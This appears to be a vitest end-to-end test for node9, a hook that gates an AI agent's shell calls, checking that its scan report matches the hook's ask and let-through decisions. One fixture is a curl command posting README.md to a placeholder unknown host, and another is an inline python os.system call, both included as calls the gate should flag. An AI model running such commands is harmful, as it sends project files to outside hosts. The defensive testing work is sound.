// A call the gate judges after an outside read and lets through is not a
// review. End to end on a clean HOME: the real hook with a daemon decides each
// call of one session, then `node9 scan --json` reads the same session from
// its transcript. The scan's review rows must be exactly the calls the hook
// asked about; the ones it recorded and let through are counted apart.
//
// Requires `npm run build` (the `pretest` script does it).
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import fs from 'fs';
import path from 'path';
import { spawnSync } from 'child_process';
import { CLI, cliExists, startDaemonHook, type DaemonHook } from './helpers/daemon-hook';

const SESSION = '11111111-2222-4333-8444-555555555555';
const READ = 'gh issue view 7 --repo acme/app';
const READ_OUT = 'Title: crash on start\nSteps: run it twice';
// Known destinations: recorded and let through.
const LET_THROUGH = ['gh run list --limit 5', 'gh pr view 5 --repo acme/app'];
// A body sent to a host the session never knew: the hook asks.
const ASKED = 'curl -s https://unknown.example.test/x -d @README.md';
// Inline code that starts another process: asked, with its own sentence.
const INLINE = `python3 -c "import os; os.system('ls')"`;

interface ScanJson {
  totals: { blocked: number; review: number; noted?: number };
  summary: {
    byVerdict: { noted?: number };
    noted?: Array<{ checkId: string; count: number }>;
    sections: Array<{
      rules: Array<{
        name: string;
        reason?: string;
        verdict: 'block' | 'review';
        findings: Array<{ fullCommand: string; reason?: string }>;
      }>;
    }>;
  };
}

let hook: DaemonHook;
let json: ScanJson;
const live = new Map<string, 'ask' | 'allow' | 'block'>();

function toolUse(id: string, command: string, at: string, cwd: string): string {
  return JSON.stringify({
    type: 'assistant',
    sessionId: SESSION,
    timestamp: at,
    cwd,
    message: { content: [{ type: 'tool_use', id, name: 'Bash', input: { command } }] },
  });
}

function toolResult(id: string, text: string, at: string, cwd: string): string {
  return JSON.stringify({
    type: 'user',
    sessionId: SESSION,
    timestamp: at,
    cwd,
    message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: id, content: text }] },
  });
}

describe.skipIf(!cliExists || process.platform === 'win32')(
  'scan counts what the hook asks, not what it records',
  () => {
    beforeAll(async () => {
      hook = await startDaemonHook({ sessionId: SESSION });
      const bashOut = (stdout: string) => ({ stdout, stderr: '', interrupted: false });

      // The session as the hook saw it: the read, then the calls.
      const lines: string[] = [];
      let t = Date.now() - 3600_000;
      const at = () => new Date((t += 1000)).toISOString();
      const call = (command: string, out: string): void => {
        const id = `toolu_${lines.length}`;
        const r = hook.check('Bash', { command }, id);
        live.set(command, r.status === 2 ? 'block' : r.ask === 'ask' ? 'ask' : 'allow');
        lines.push(toolUse(id, command, at(), hook.proj));
        if (live.get(command) === 'block') return;
        hook.log('Bash', { command }, bashOut(out), id);
        lines.push(toolResult(id, out, at(), hook.proj));
      };
      call(READ, READ_OUT);
      for (const c of LET_THROUGH) call(c, 'ok');
      call(ASKED, 'ok');
      call(INLINE, 'ok');

      const projDir = path.join(hook.home, '.claude', 'projects', '-tmp-proj');
      fs.mkdirSync(projDir, { recursive: true });
      fs.writeFileSync(path.join(projDir, `${SESSION}.jsonl`), lines.join('\n') + '\n');

      const r = spawnSync(process.execPath, [CLI, 'scan', '--json', '--days=30'], {
        env: { ...hook.env, NODE9_NO_AUTO_DAEMON: '1' },
        encoding: 'utf8',
        timeout: 60_000,
      });
      expect(r.error).toBeUndefined();
      expect(r.status, r.stderr).toBe(0);
      json = JSON.parse(r.stdout) as ScanJson;
    }, 90_000);

    afterAll(() => hook?.dispose());

    it('the hook lets the known destinations through and asks about the rest', () => {
      expect(live.get(READ)).toBe('allow');
      for (const c of LET_THROUGH) expect(live.get(c), c).toBe('allow');
      expect(live.get(ASKED)).toBe('ask');
      expect(live.get(INLINE)).toBe('ask');
    });

    it('the review rows of the scan are exactly the calls the hook asked about', () => {
      const rows = json.summary.sections.flatMap((s) => s.rules.flatMap((r) => r.findings));
      expect(rows.map((f) => f.fullCommand).sort()).toEqual([ASKED, INLINE].sort());
      expect(json.totals.review).toBe(2);
      expect(json.totals.blocked).toBe(0);
    });

    it('what was recorded and let through is counted apart, under its check', () => {
      expect(json.totals.noted).toBe(LET_THROUGH.length);
      expect(json.summary.byVerdict.noted).toBe(LET_THROUGH.length);
      expect(json.summary.noted).toEqual([
        { checkId: 'behavior.untrusted-content', count: LET_THROUGH.length },
      ]);
    });

    it('a second run, read from the per-file cache, counts the same', () => {
      const r = spawnSync(process.execPath, [CLI, 'scan', '--json', '--days=30'], {
        env: { ...hook.env, NODE9_NO_AUTO_DAEMON: '1' },
        encoding: 'utf8',
        timeout: 60_000,
      });
      expect(r.error).toBeUndefined();
      expect(r.status, r.stderr).toBe(0);
      const again = JSON.parse(r.stdout) as ScanJson;
      expect(again.totals).toEqual(json.totals);
      expect(again.summary.noted).toEqual(json.summary.noted);
    });

    it('the text report says it in one quiet line, outside the review count', () => {
      const r = spawnSync(process.execPath, [CLI, 'scan', '--days=30', '--compact'], {
        env: { ...hook.env, NODE9_NO_AUTO_DAEMON: '1', NO_COLOR: '1' },
        encoding: 'utf8',
        timeout: 60_000,
      });
      expect(r.error).toBeUndefined();
      expect(r.status, r.stderr).toBe(0);
      expect(r.stdout).toMatch(/2\s+would have asked/);
      expect(r.stdout).toContain(
        '2 more actions were checked and let through, nobody asked (Send data to a new destination)'
      );
    });

    it('the full list names the calls that were let through, under their check', () => {
      const r = spawnSync(process.execPath, [CLI, 'scan', '--days=30', '--drill-down'], {
        env: { ...hook.env, NODE9_NO_AUTO_DAEMON: '1', NO_COLOR: '1' },
        encoding: 'utf8',
        timeout: 60_000,
      });
      expect(r.error).toBeUndefined();
      expect(r.status, r.stderr).toBe(0);
      const after = r.stdout.slice(r.stdout.indexOf('checked and let through'));
      for (const c of LET_THROUGH) expect(after, c).toContain(c);
      // The sentence says what happened, and claims nothing about why.
      expect(after).toContain('recorded and let through');
      expect(after).not.toContain('known one');
    });

    it('each review row carries the sentence the hook shows for that call', () => {
      // On the row, or on the group's line when the group holds one sentence.
      const sentenceOf = (command: string): string | undefined => {
        for (const group of json.summary.sections.flatMap((s) => s.rules)) {
          const row = group.findings.find((f) => f.fullCommand === command);
          if (row) return row.reason ?? group.reason;
        }
        return undefined;
      };
      expect(sentenceOf(INLINE)).toMatch(/runs other commands or processes/);
      expect(sentenceOf(ASKED)).toMatch(/unknown\.example\.test/);
    });
  }
);
